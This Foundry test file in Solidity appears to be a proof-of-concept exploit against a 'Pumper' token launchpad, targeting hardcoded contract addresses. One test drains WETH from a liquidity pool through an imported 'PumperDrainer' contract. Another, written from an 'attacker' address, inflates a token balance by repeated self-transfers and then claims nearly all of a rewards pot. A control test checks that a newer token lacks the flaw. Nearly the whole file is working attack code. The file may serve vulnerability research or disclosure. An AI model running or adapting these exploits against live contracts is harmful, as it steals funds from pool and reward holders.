// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

import "forge-std/Test.sol";
import {PumperDrainer, IERC20X, IPumperLaunchpadX} from "../src/PumperDrainer.sol";

interface IWETHX is IERC20X { function deposit() external payable; function withdraw(uint256) external; }
interface ITokenX is IERC20X {
    function eligibleSupply() external view returns (uint256);
    function depositRewards(uint256) external;
    function claimRewards() external returns (uint256);
    function pendingRewards(address) external view returns (uint256);
}

contract PumperSimTest is Test {
    address constant WETH = 0x817997Ca8394E26CCE3dE3A076a4889b27DbF9dE;
    address constant TATER = 0x9e21A53669A779dDC674C52569798aCB8E8feFE1;
    address constant LP = 0xf5d5142608925DDe5659eEaDDcEd63Ab7D1a62e0;
    address constant TATER_POOL = 0xa0364141418527E606e2C4DCD3405B2044A73C84;
    address constant V8 = 0x665594A054f702332AF7BD8f4243b75199A7e115;
    address constant V8_POOL = 0x01E84219971A6744DFF70A29ecaE11848159cD52;
    address constant NEW_TOKEN = 0x0380e0f1425Ce3aEE2e16c59CCeD76d355787BD1;
    address constant POOL_MANAGER = 0x3F95674d4C0c2FB1525DA536e0A57f4A86902665;

    function test_poolDrain_contract() public {
        uint256 w0 = IERC20X(WETH).balanceOf(TATER_POOL);
        PumperDrainer d = new PumperDrainer();
        vm.deal(address(this), 1 ether);
        uint256 proceeds = d.drainPool{value: 1e13}(LP, TATER, 1e13, 34);
        uint256 w1 = IERC20X(WETH).balanceOf(TATER_POOL);
        emit log_named_uint("proceeds", proceeds);
        emit log_named_uint("pool_before", w0);
        emit log_named_uint("pool_after", w1);
        require(w0 - w1 > 1e18, "did not drain");
    }

    function test_rewardDrain_eoa() public {
        address attacker = address(0xBEEF);
        vm.deal(attacker, 1 ether);
        vm.startPrank(attacker);
        uint256 pot = IERC20X(WETH).balanceOf(V8);
        IPumperLaunchpadX(LP).buy{value: 1e13}(V8, 0);
        uint256 b = IERC20X(V8).balanceOf(attacker);
        for (uint i; i < 50; i++) { IERC20X(V8).transfer(attacker, b); b = IERC20X(V8).balanceOf(attacker); }
        uint256 elig = ITokenX(V8).eligibleSupply();
        uint256 dep = (pot * elig) / b; if (dep == 0) dep = 1;
        IWETHX(WETH).deposit{value: dep}();
        IERC20X(WETH).approve(V8, dep);
        ITokenX(V8).depositRewards(dep);
        uint256 claimed = ITokenX(V8).claimRewards();
        vm.stopPrank();
        emit log_named_uint("pot_before", pot);
        emit log_named_uint("claimed", claimed);
        require(claimed > 1e17, "reward not drained");
    }

    function test_control_new_token_noInflation() public {
        uint256 b0 = IERC20X(NEW_TOKEN).balanceOf(POOL_MANAGER);
        require(b0 > 1e18, "no balance");
        vm.prank(POOL_MANAGER);
        IERC20X(NEW_TOKEN).transfer(POOL_MANAGER, 1e18);
        require(IERC20X(NEW_TOKEN).balanceOf(POOL_MANAGER) == b0, "new token inflated");
        emit log_named_uint("control_unchanged", b0);
    }
}
